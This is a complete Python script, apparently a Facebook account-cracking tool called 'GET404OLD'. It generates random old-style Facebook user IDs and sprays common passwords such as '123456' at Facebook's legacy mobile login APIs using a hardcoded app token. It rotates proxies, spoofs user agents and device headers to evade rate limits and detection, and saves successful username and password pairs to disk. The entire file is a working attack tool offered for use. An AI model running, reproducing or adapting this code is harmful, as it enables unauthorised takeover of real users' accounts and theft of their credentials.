import argparse
import csv
import json
import os
import random
import re
import shutil
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timedelta

import requests

requests.urllib3.disable_warnings()

SCRIPT_NAME = "GET404OLD"
BRAND_NAME = "Iam404ali"
VERSION = "4.3"

DEFAULT_PASSWORDS_M1 = ("123456", "1234567", "12345678", "123456789")
DEFAULT_PASSWORDS_M2 = ("123456", "123123", "1234567", "12345678", "123456789")

state_lock = threading.Lock()
io_lock = threading.Lock()
stop_event = threading.Event()

oks = []
cps = []
auth_401_count = 0
processed_uids = set()
error_breakdown = {"timeout": 0, "http_429": 0, "json_err": 0, "other": 0}
debug_samples_written = 0
loop_count = 0
start_time = 0.0
last_render = 0.0

# ANSI colors
R = "\033[38;5;196m"
G = "\033[38;5;46m"
Y = "\033[38;5;220m"
C = "\033[38;5;51m"
M = "\033[38;5;141m"
W = "\033[1;37m"
RESET = "\033[0m"


def term_cols():
    try:
        return max(44, shutil.get_terminal_size(fallback=(80, 24)).columns)
    except Exception:
        return 80


def strip_ansi(text):
    return re.sub(r"\033\[[0-9;]*m", "", text)


def fit_line(colored_text, max_cols=None):
    cols = (max_cols or term_cols()) - 1
    plain = strip_ansi(colored_text)
    if len(plain) <= cols:
        return colored_text
    keep = max(10, cols - 3)
    return f"{RESET}{plain[:keep]}..."


class ProxyPool:
    def __init__(self, proxies=None):
        self._proxies = [p.strip() for p in (proxies or []) if p.strip()]
        self._bad = set()
        self._idx = 0
        self._lock = threading.Lock()

    @property
    def enabled(self):
        return len(self._proxies) > 0

    def next_proxy(self):
        if not self._proxies:
            return None
        with self._lock:
            alive = [p for p in self._proxies if p not in self._bad]
            if not alive:
                self._bad.clear()
                alive = self._proxies
            proxy = alive[self._idx % len(alive)]
            self._idx += 1
        return {"http": proxy, "https": proxy}

    def mark_bad(self, proxy_dict):
        if not proxy_dict:
            return
        raw = proxy_dict.get("https") or proxy_dict.get("http")
        if raw:
            with self._lock:
                self._bad.add(raw)


class AdaptivePacer:
    def __init__(self, base_delay=0.0, max_delay=4.0):
        self.delay = base_delay
        self.base_delay = base_delay
        self.max_delay = max_delay
        self.streak_429 = 0
        self._lock = threading.Lock()

    def on_throttle(self):
        with self._lock:
            self.streak_429 += 1
            self.delay = min(self.max_delay, max(0.4, self.delay * 1.8 + 0.35))

    def on_success(self):
        with self._lock:
            self.streak_429 = 0
            if self.delay > self.base_delay:
                self.delay = max(self.base_delay, self.delay * 0.85)

    def wait(self):
        with self._lock:
            d = self.delay
        if d > 0:
            time.sleep(min(d + random.uniform(0, 0.15), self.max_delay))


def clear():
    os.system("cls" if "win" in sys.platform else "clear")


def set_title(text):
    sys.stdout.write(f"\x1b]2;{text}\x07")
    sys.stdout.flush()


def banner():
    clear()
    cols = min(64, term_cols())
    inner = cols - 2
    set_title(f"{SCRIPT_NAME} v{VERSION} | {BRAND_NAME}")
    line1 = f"{SCRIPT_NAME} v{VERSION} - {BRAND_NAME}"[:inner].center(inner)
    line2 = "Responsive CLI | Pooled + Resume"[:inner].center(inner)
    print(f"{G}+{'-' * inner}+")
    print(f"|{W}{line1}{G}|")
    print(f"|{C}{line2}{G}|")
    print(f"+{'-' * inner}+{RESET}")


def creation_year(uid):
    uid = str(uid)
    if len(uid) == 15:
        if uid.startswith((
            "1000000000", "100000000", "10000000",
            "1000000", "1000001", "1000002", "1000003", "1000004", "1000005",
        )):
            return "2009"
        if uid.startswith(("1000006", "1000007", "1000008", "1000009", "100001")):
            return "2010"
        if uid.startswith(("100002", "100003")):
            return "2011"
        if uid.startswith("100004"):
            return "2012"
        if uid.startswith(("100005", "100006")):
            return "2013"
        if uid.startswith(("100007", "100008")):
            return "2014"
        if uid.startswith("100009"):
            return "2015"
        if uid.startswith("10001"):
            return "2016"
        if uid.startswith("10002"):
            return "2017"
        if uid.startswith("10003"):
            return "2018"
        if uid.startswith("10004"):
            return "2019"
        if uid.startswith("10005"):
            return "2020"
        if uid.startswith("10006"):
            return "2021"
        if uid.startswith(("10007", "10008")):
            return "2022"
        if uid.startswith("10009"):
            return "2023"
        return "OLD"
    if len(uid) in (9, 10):
        return "2008"
    if len(uid) == 8:
        return "2007"
    if len(uid) == 7:
        return "2006"
    if len(uid) == 14 and uid.startswith("61"):
        return "2024"
    return "UNK"


def random_ua():
    major = random.randint(120, 141)
    build = random.randint(4500, 7400)
    patch = random.randint(10, 220)
    win = random.choice(["10.0", "11.0"])
    return (
        f"Mozilla/5.0 (Windows NT {win}; Win64; x64) "
        f"AppleWebKit/537.36 (KHTML, like Gecko) "
        f"Chrome/{major}.0.{build}.{patch} Safari/537.36"
    )


def get_output_dir():
    preferred = f"/sdcard/{SCRIPT_NAME}"
    try:
        os.makedirs(preferred, exist_ok=True)
        probe = os.path.join(preferred, ".probe")
        with open(probe, "w", encoding="utf-8") as f:
            f.write("1")
        os.remove(probe)
        return preferred
    except OSError:
        fallback = os.path.join(os.getcwd(), f"{SCRIPT_NAME}_results")
        os.makedirs(fallback, exist_ok=True)
        return fallback


def load_lines_file(path):
    if not path or not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [ln.strip() for ln in f if ln.strip() and not ln.strip().startswith("#")]


def save_debug_sample(out_dir, status_code, payload):
    global debug_samples_written
    with io_lock:
        if debug_samples_written >= 15:
            return
        path = os.path.join(out_dir, f"{SCRIPT_NAME}-debug.jsonl")
        rec = {
            "ts": datetime.now().isoformat(timespec="seconds"),
            "status_code": status_code,
            "error": payload.get("error") if isinstance(payload, dict) else str(payload)[:240],
        }
        with open(path, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec) + "\n")
        debug_samples_written += 1


def save_state(out_dir, run_id, mode_label, method_code, total):
    state_path = os.path.join(out_dir, f"{SCRIPT_NAME}-state.json")
    with state_lock:
        payload = {
            "script": SCRIPT_NAME,
            "version": VERSION,
            "run_id": run_id,
            "mode": mode_label,
            "method": f"M{method_code}",
            "total": total,
            "processed_count": len(processed_uids),
            "ok_count": len(oks),
            "cp_count": len(cps),
            "auth_401_count": auth_401_count,
            "errors": dict(error_breakdown),
            "processed_uids": sorted(processed_uids)[-50000:],
            "updated_at": datetime.now().isoformat(timespec="seconds"),
        }
    tmp_path = state_path + ".tmp"
    with io_lock:
        with open(tmp_path, "w", encoding="utf-8") as f:
            json.dump(payload, f, indent=2)
        os.replace(tmp_path, state_path)


def load_state(out_dir):
    state_path = os.path.join(out_dir, f"{SCRIPT_NAME}-state.json")
    if not os.path.exists(state_path):
        return None
    try:
        with open(state_path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return None


def save_record(out_dir, category, uid, pw, method_name, detail=""):
    stamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    year = creation_year(uid)
    txt_path = os.path.join(out_dir, f"{SCRIPT_NAME}-{category}.txt")
    csv_path = os.path.join(out_dir, f"{SCRIPT_NAME}-results.csv")
    txt_line = f"{uid}|{pw}|{year}|{method_name}|{detail}|{stamp}\n"

    with io_lock:
        with open(txt_path, "a", encoding="utf-8") as f:
            f.write(txt_line)
        write_header = not os.path.exists(csv_path)
        with open(csv_path, "a", newline="", encoding="utf-8") as cf:
            writer = csv.writer(cf)
            if write_header:
                writer.writerow(["status", "uid", "password", "year", "method", "detail", "timestamp"])
            writer.writerow([category, uid, pw, year, method_name, detail, stamp])


def parse_json_safe(resp):
    try:
        return resp.json()
    except ValueError:
        try:
            return json.loads(resp.text)
        except Exception:
            return None


def classify_response(status_code, payload):
    if status_code == 429:
        return "THROTTLE", "HTTP_429"
    if not isinstance(payload, dict):
        return "ERR_JSON", "BAD_JSON"
    if payload.get("session_key") or payload.get("access_token"):
        return "OK", "ACTIVE_SESSION"

    err = payload.get("error")
    if isinstance(err, dict):
        code = err.get("code")
        subcode = err.get("error_subcode")
        msg = str(err.get("message", "")).lower()
        user_msg = str(err.get("error_user_msg", "")).lower()
        combined = f"{msg} {user_msg}"

        if subcode in (450, 451, 452, 459, 490) or any(
            k in combined for k in ("checkpoint", "temporarily locked", "confirm your identity")
        ):
            return "CP", f"CP_{subcode or code}"
        if any(k in combined for k in ("too many requests", "rate limit", "temporarily blocked")):
            return "THROTTLE", "RATE_LIMIT"
        if code == 401 or status_code == 401:
            return "AUTH_401", f"CODE_401_{subcode or 0}"
        return "NO", "AUTH_REJECTED"
    return "NO", ""


def generate_uids(mode, series_choice, limit):
    uids = []
    seen = set()
    while len(uids) < limit:
        if mode == "1":
            upper = 1999999999 if series_choice == "1" else 4999999999
            uid = "10000" + str(random.randint(1000000000, upper))
        elif mode == "2":
            prefix = random.choice(["100003", "100004"])
            uid = prefix + "".join(random.choices("0123456789", k=9))
        else:
            uid = "1000004" + "".join(random.choices("0123456789", k=8))
        if uid not in seen:
            seen.add(uid)
            uids.append(uid)
    return uids


def print_hit(tag, uid, pw, detail):
    yr = creation_year(uid)
    color = G if tag == "OK" else Y
    line = f"{color}[{tag}] {W}{uid} {C}| {color}{pw} {C}| {M}{yr} {C}| {detail}{RESET}"
    with io_lock:
        sys.stdout.write("\r\033[2K")
        print(fit_line(line))
        sys.stdout.flush()


def render_dashboard(method_label, total, pacer, force=False):
    global last_render
    now = time.time()
    if not force and (now - last_render) < 0.2:
        return
    last_render = now

    with state_lock:
        done = loop_count
        ok_n = len(oks)
        cp_n = len(cps)
        a401_n = auth_401_count
        err_n = sum(error_breakdown.values())

    elapsed = max(now - start_time, 0.001)
    speed = done / elapsed
    rem = max(total - done, 0)
    eta = str(timedelta(seconds=int(rem / speed) if speed > 0.05 else 0))
    pct = (done / total * 100) if total else 0.0
    cols = term_cols()

    if cols < 68:
        line = (
            f"{C}{done}/{total}({pct:.0f}%){RESET} "
            f"{G}OK:{ok_n}{RESET} {Y}CP:{cp_n}{RESET} {M}401:{a401_n}{RESET} {C}{speed:.1f}/s{RESET}"
        )
    else:
        line = (
            f"{C}[{method_label}]{RESET} {W}{done}/{total}{RESET}({Y}{pct:.1f}%{RESET}) "
            f"{G}OK:{ok_n}{RESET} {Y}CP:{cp_n}{RESET} {M}401:{a401_n}{RESET} {R}E:{err_n}{RESET} "
            f"{C}{speed:.1f}/s{RESET} ETA:{W}{eta}{RESET} D:{Y}{pacer.delay:.1f}s{RESET}"
        )

    with io_lock:
        sys.stdout.write("\r\033[2K" + fit_line(line, cols))
        sys.stdout.flush()


def attempt_m1(uid, session, passwords, proxy_dict, pacer, out_dir, debug):
    headers = {
        "User-Agent": random_ua(),
        "Content-Type": "application/x-www-form-urlencoded",
        "Host": "graph.facebook.com",
        "X-FB-Net-HNI": str(random.randint(20000, 49999)),
        "X-FB-SIM-HNI": str(random.randint(20000, 49999)),
        "X-FB-Connection-Type": "MOBILE.LTE",
        "X-FB-HTTP-Engine": "Liger",
    }
    saw_401 = ""
    for pw in passwords:
        if stop_event.is_set():
            return None
        pacer.wait()
        data = {
            "adid": str(uuid.uuid4()),
            "format": "json",
            "device_id": str(uuid.uuid4()),
            "cpl": "true",
            "family_device_id": str(uuid.uuid4()),
            "credentials_type": "device_based_login_password",
            "error_detail_type": "button_with_disabled",
            "source": "device_based_login",
            "email": uid,
            "password": pw,
            "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
            "generate_session_cookies": "1",
            "locale": "en_US",
            "client_country_code": "US",
            "method": "auth.login",
            "fb_api_req_friendly_name": "authenticate",
            "api_key": "882a8490361da98702bf97a021ddc14d",
        }
        resp = session.post(
            "https://b-graph.facebook.com/auth/login",
            data=data,
            headers=headers,
            proxies=proxy_dict,
            allow_redirects=False,
            timeout=12,
        )
        payload = parse_json_safe(resp)
        status, detail = classify_response(resp.status_code, payload)
        if status == "THROTTLE":
            pacer.on_throttle()
            if debug:
                save_debug_sample(out_dir, resp.status_code, payload)
            return ("ERR_429", "", detail)
        if status in ("OK", "CP"):
            pacer.on_success()
            return (status, pw, detail)
        if status == "AUTH_401":
            if not saw_401:
                saw_401 = detail
                if debug:
                    save_debug_sample(out_dir, resp.status_code, payload)
        elif status == "ERR_JSON":
            if debug:
                save_debug_sample(out_dir, resp.status_code, payload)
            return ("ERR_JSON", "", "BAD_JSON")
    pacer.on_success()
    return ("AUTH_401", "", saw_401) if saw_401 else None


def attempt_m2(uid, session, passwords, proxy_dict, pacer, out_dir, debug):
    headers = {
        "x-fb-connection-bandwidth": str(random.randint(20000000, 35000000)),
        "x-fb-sim-hni": str(random.randint(20000, 49999)),
        "x-fb-net-hni": str(random.randint(20000, 49999)),
        "x-fb-connection-quality": "EXCELLENT",
        "x-fb-connection-type": "cell.CTRadioAccessTechnologyHSDPA",
        "User-Agent": random_ua(),
        "x-fb-http-engine": "Liger",
    }
    saw_401 = ""
    for pw in passwords:
        if stop_event.is_set():
            return None
        pacer.wait()
        params = {
            "format": "json",
            "email": uid,
            "password": pw,
            "credentials_type": "device_based_login_password",
            "generate_session_cookies": "1",
            "error_detail_type": "button_with_disabled",
            "source": "device_based_login",
            "meta_inf_fbmeta": " ",
            "currently_logged_in_userid": "0",
            "method": "GET",
            "locale": "en_US",
            "client_country_code": "US",
            "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
            "fb_api_req_friendly_name": "authenticate",
            "cpl": "true",
        }
        resp = session.get(
            "https://b-api.facebook.com/method/auth.login",
            params=params,
            headers=headers,
            proxies=proxy_dict,
            timeout=12,
        )
        payload = parse_json_safe(resp)
        status, detail = classify_response(resp.status_code, payload)
        if status == "THROTTLE":
            pacer.on_throttle()
            if debug:
                save_debug_sample(out_dir, resp.status_code, payload)
            return ("ERR_429", "", detail)
        if status in ("OK", "CP"):
            pacer.on_success()
            return (status, pw, detail)
        if status == "AUTH_401":
            if not saw_401:
                saw_401 = detail
                if debug:
                    save_debug_sample(out_dir, resp.status_code, payload)
        elif status == "ERR_JSON":
            if debug:
                save_debug_sample(out_dir, resp.status_code, payload)
            return ("ERR_JSON", "", "BAD_JSON")
    pacer.on_success()
    return ("AUTH_401", "", saw_401) if saw_401 else None


def worker(uid, method_code, total, passwords, proxy_pool, pacer, out_dir, run_id, mode_label, debug):
    global loop_count, auth_401_count
    if stop_event.is_set():
        return

    tls = getattr(worker, "tls", None)
    if tls is None:
        tls = threading.local()
        worker.tls = tls

    session = getattr(tls, "session", None)
    if session is None:
        session = requests.Session()
        adapter = requests.adapters.HTTPAdapter(pool_connections=16, pool_maxsize=32, max_retries=1)
        session.mount("https://", adapter)
        session.mount("http://", adapter)
        tls.session = session

    proxy_dict = proxy_pool.next_proxy() if proxy_pool.enabled else None

    try:
        if method_code == "1":
            result = attempt_m1(uid, session, passwords, proxy_dict, pacer, out_dir, debug)
            label = "M1"
        else:
            result = attempt_m2(uid, session, passwords, proxy_dict, pacer, out_dir, debug)
            label = "M2"

        if result:
            status, pw, detail = result
            if status in ("OK", "CP"):
                with state_lock:
                    if status == "OK":
                        oks.append((uid, pw))
                    else:
                        cps.append((uid, pw))
                save_record(out_dir, status, uid, pw, label, detail)
                print_hit(status, uid, pw, detail)
            elif status == "AUTH_401":
                with state_lock:
                    auth_401_count += 1
            elif status == "ERR_429":
                proxy_pool.mark_bad(proxy_dict)
                with state_lock:
                    error_breakdown["http_429"] += 1
            elif status == "ERR_JSON":
                with state_lock:
                    error_breakdown["json_err"] += 1
    except requests.Timeout:
        with state_lock:
            error_breakdown["timeout"] += 1
    except Exception:
        proxy_pool.mark_bad(proxy_dict)
        with state_lock:
            error_breakdown["other"] += 1
    finally:
        with state_lock:
            processed_uids.add(uid)
            loop_count += 1
            done_now = loop_count
        if done_now % 250 == 0:
            save_state(out_dir, run_id, mode_label, method_code, total)
        render_dashboard(f"{SCRIPT_NAME}-M{method_code}", total, pacer)


def run_engine(
    uids,
    mode_label,
    method_code,
    workers,
    passwords,
    proxies,
    base_delay=0.0,
    resume=False,
    interactive=True,
    debug=False,
):
    global loop_count, auth_401_count, debug_samples_written, start_time
    stop_event.clear()
    oks.clear()
    cps.clear()
    auth_401_count = 0
    debug_samples_written = 0
    processed_uids.clear()
    for k in error_breakdown:
        error_breakdown[k] = 0
    loop_count = 0
    start_time = time.time()

    out_dir = get_output_dir()
    if resume:
        prev = load_state(out_dir)
        if prev and isinstance(prev.get("processed_uids"), list):
            skip = set(prev["processed_uids"])
            uids = [u for u in uids if u not in skip]

    effective_delay = base_delay if base_delay > 0 else (0.25 if not proxies else 0.0)
    total = len(uids)
    run_id = datetime.now().strftime("%Y%m%d_%H%M%S")
    proxy_pool = ProxyPool(proxies)
    pacer = AdaptivePacer(base_delay=effective_delay, max_delay=4.0)

    banner()
    cols = min(64, term_cols())
    print(f"{C}[i] Run: {W}{run_id} {C}| Mode: {W}{mode_label}")
    print(f"{C}[i] M{method_code} | T:{W}{workers} {C}| Q:{W}{total} {C}| P:{W}{len(proxies)} {C}| D:{W}{effective_delay:.2f}s")
    print(f"{C}[i] Out: {W}{fit_line(out_dir)}")
    print("-" * cols)

    try:
        with ThreadPoolExecutor(max_workers=workers) as pool:
            futures = [
                pool.submit(
                    worker,
                    uid,
                    method_code,
                    total,
                    passwords,
                    proxy_pool,
                    pacer,
                    out_dir,
                    run_id,
                    mode_label,
                    debug,
                )
                for uid in uids
            ]
            for fut in as_completed(futures):
                if stop_event.is_set():
                    break
                fut.result()
    except KeyboardInterrupt:
        stop_event.set()
        print(f"\n{Y}[!] Stopped. Saving checkpoint...{RESET}")

    render_dashboard(f"{SCRIPT_NAME}-M{method_code}", total, pacer, force=True)
    save_state(out_dir, run_id, mode_label, method_code, total)

    elapsed = round(time.time() - start_time, 2)
    summary = {
        "script": SCRIPT_NAME,
        "version": VERSION,
        "run_id": run_id,
        "mode": mode_label,
        "method": f"M{method_code}",
        "processed": loop_count,
        "queue_total": total,
        "ok": len(oks),
        "cp": len(cps),
        "auth_401": auth_401_count,
        "errors": dict(error_breakdown),
        "base_delay": effective_delay,
        "elapsed_sec": elapsed,
        "output_dir": out_dir,
    }
    summary_path = os.path.join(out_dir, f"{SCRIPT_NAME}-summary.json")
    with open(summary_path, "w", encoding="utf-8") as f:
        json.dump(summary, f, indent=2)

    div = "=" * cols
    print(f"\n{div}")
    print(f"{G}SUMMARY - {SCRIPT_NAME}{RESET}")
    print(f"  Done     : {loop_count}/{total} ({elapsed}s)")
    print(f"  OK / CP  : {G}{len(oks)}{RESET} / {Y}{len(cps)}{RESET} | 401: {M}{auth_401_count}{RESET}")
    print(
        f"  Err      : t={error_breakdown['timeout']} 429={error_breakdown['http_429']} "
        f"j={error_breakdown['json_err']} o={error_breakdown['other']}"
    )
    print(f"  Summary  : {fit_line(summary_path)}")
    print(div)
    if interactive:
        input(f"{C}Press Enter...{RESET}")


def prompt_int(label, default_val, min_val=1, max_val=500000):
    raw = input(f"{C}[?] {label} [{default_val}]: {W}").strip()
    if not raw:
        return default_val
    if raw.isdigit() and min_val <= int(raw) <= max_val:
        return int(raw)
    return default_val


def prompt_choice(prompt_text, valid_options, default_val):
    opts_display = "/".join(valid_options)
    while True:
        raw = input(f"{C}[?] {prompt_text} ({opts_display}) [{default_val}]: {W}").strip()
        if not raw:
            return default_val
        if raw in valid_options:
            return raw
        print(f"{R}[!] Use: {opts_display}{RESET}")


def menu():
    while True:
        banner()
        print(f"{W}[1]{G} ALL SERIES (2010-2014)")
        print(f"{W}[2]{G} 100003 / 100004 SERIES")
        print(f"{W}[3]{G} 2009-2010 SERIES (1000004x)")
        print(f"{W}[4]{C} Load UID File + Passwords")
        print(f"{W}[5]{M} Resume Checkpoint")
        print(f"{W}[6]{Y} Inspect Summary")
        print(f"{W}[0]{R} Exit{RESET}")
        print("-" * min(64, term_cols()))

        choice = prompt_choice("Select", ["0", "1", "2", "3", "4", "5", "6"], "1")
        if choice == "0":
            break
        if choice == "6":
            summary_path = os.path.join(get_output_dir(), f"{SCRIPT_NAME}-summary.json")
            banner()
            print(open(summary_path, encoding="utf-8").read() if os.path.exists(summary_path) else "No summary yet.")
            input(f"{C}Press Enter...{RESET}")
            continue
        if choice == "5":
            out_dir = get_output_dir()
            prev = load_state(out_dir)
            if not prev:
                print(f"{R}[!] No checkpoint found.{RESET}")
                time.sleep(1.2)
                continue
            limit = prompt_int("Batch size", 5000, 1, 200000)
            uids = generate_uids("1", "1", limit)
            prev_m = str(prev.get("method", "1")).replace("M", "")
            run_engine(
                uids,
                "RESUME",
                prev_m if prev_m in ("1", "2") else "1",
                12,
                DEFAULT_PASSWORDS_M1,
                [],
                resume=True,
            )
            continue

        print(f"{W}[1]{G} Method 1 (Graph)  {W}[2]{G} Method 2 (Legacy)")
        method_code = prompt_choice("Method", ["1", "2"], "1")
        passwords = DEFAULT_PASSWORDS_M1 if method_code == "1" else DEFAULT_PASSWORDS_M2
        proxy_file = input(f"{C}[?] Proxy file (optional): {W}").strip()
        proxies = load_lines_file(proxy_file)
        default_threads = 30 if proxies else 12
        workers = prompt_int("Threads", default_threads, 1, 120)

        if choice == "4":
            uid_file = input(f"{C}[?] UID file: {W}").strip()
            uids = load_lines_file(uid_file)
            if not uids:
                print(f"{R}[!] Empty/missing UID file.{RESET}")
                time.sleep(1.2)
                continue
            pw_raw = input(f"{C}[?] Passwords (comma, blank=default): {W}").strip()
            if pw_raw:
                passwords = tuple(p.strip() for p in pw_raw.split(",") if p.strip())
            run_engine(uids, "FILE-IMPORT", method_code, workers, passwords, proxies, resume=False)
            continue

        mode = choice
        mode_label = "ALL" if mode == "1" else ("34" if mode == "2" else "2009")
        sub = "1"
        if mode == "1":
            print(f"{W}[1]{G} Lower  {W}[2]{G} Upper")
            sub = prompt_choice("Range", ["1", "2"], "1")
        limit = prompt_int("UID limit", 5000, 1, 200000)
        uids = generate_uids(mode, sub, limit)
        run_engine(uids, mode_label, method_code, workers, passwords, proxies, resume=False)


def parse_args():
    p = argparse.ArgumentParser(description=f"{SCRIPT_NAME} v{VERSION}")
    p.add_argument("--mode", choices=["1", "2", "3"], default="1")
    p.add_argument("--series-sub", choices=["1", "2"], default="1")
    p.add_argument("--limit", type=int, default=0)
    p.add_argument("--threads", type=int, default=0)
    p.add_argument("--method", choices=["1", "2"], default="1")
    p.add_argument("--uid-file", default="")
    p.add_argument("--proxy-file", default="")
    p.add_argument("--passwords", default="")
    p.add_argument("--base-delay", type=float, default=0.0)
    p.add_argument("--resume", action="store_true")
    p.add_argument("--debug", action="store_true")
    return p.parse_args()


if __name__ == "__main__":
    args = parse_args()
    if args.uid_file or args.limit > 0:
        uids = load_lines_file(args.uid_file) if args.uid_file else generate_uids(args.mode, args.series_sub, args.limit)
        pw_list = (
            tuple(x.strip() for x in args.passwords.split(",") if x.strip())
            if args.passwords
            else (DEFAULT_PASSWORDS_M1 if args.method == "1" else DEFAULT_PASSWORDS_M2)
        )
        proxies = load_lines_file(args.proxy_file)
        threads = args.threads if args.threads > 0 else (30 if proxies else 12)
        run_engine(
            uids,
            "CLI-FILE" if args.uid_file else f"CLI-{args.mode}",
            args.method,
            threads,
            pw_list,
            proxies,
            base_delay=args.base_delay,
            resume=args.resume,
            interactive=False,
            debug=args.debug,
        )
    else:
        menu()
